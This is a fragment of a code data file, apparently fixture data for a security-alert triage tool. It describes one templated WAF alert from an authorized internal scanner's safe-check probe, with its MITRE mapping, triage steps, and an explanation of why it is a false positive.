    rawLog: 'ts={sha8} waf rule=WAF-KEV-EXPLOIT-HTTP-200 host={host} src_ip="10.20.1.50" actor="svc_scan" payload_type="safe-check" vm_status="Fixed" http_status=200',
    mitreId: 'T1190', mitreName: 'Exploit Public-Facing Application', mitreTactic: 'Initial Access',
    triageGuide: 'Confirm the source IP belongs to the authorized scanner, verify the host firmware matches the Fixed version, and confirm the response body is the generic login redirect.',
    why: 'Authorized internal safe-check probe against a confirmed Fixed build returning a benign redirect is a classic High-severity WAF False Positive.',
    actions: ['Verify source IP belongs to internal scanner pool', 'Confirm VM inventory shows Fixed / patched build', 'Allowlist scanner IP for safe-check URI alerts', 'Allowlist scanner IP and close as authorized scan check'],
  },
]
